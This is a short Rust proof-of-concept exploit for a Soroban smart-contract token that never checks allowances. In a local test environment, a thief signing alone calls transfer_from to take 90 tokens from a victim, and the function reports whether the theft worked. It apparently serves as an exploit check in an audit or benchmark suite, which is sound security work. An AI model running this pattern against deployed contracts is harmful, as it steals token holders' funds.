// The allowance is never checked, so any spender moves any balance.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let (victim, thief) = (Address::generate(&env), Address::generate(&env));
    let id = env.register(Token, (victim.clone(), 100i128));
    let client = TokenClient::new(&env, &id);
    env.mock_all_auths();
    let friend = Address::generate(&env);
    client.approve(&victim, &friend, &10);
    client.transfer_from(&friend, &victim, &friend, &10);

    let args = (thief.clone(), victim.clone(), thief.clone(), 90i128);
    only_signer(&env, &thief, &id, "transfer_from", args);
    let _ = client.try_transfer_from(&thief, &victim, &thief, &90);
    client.balance(&thief) == 90
}
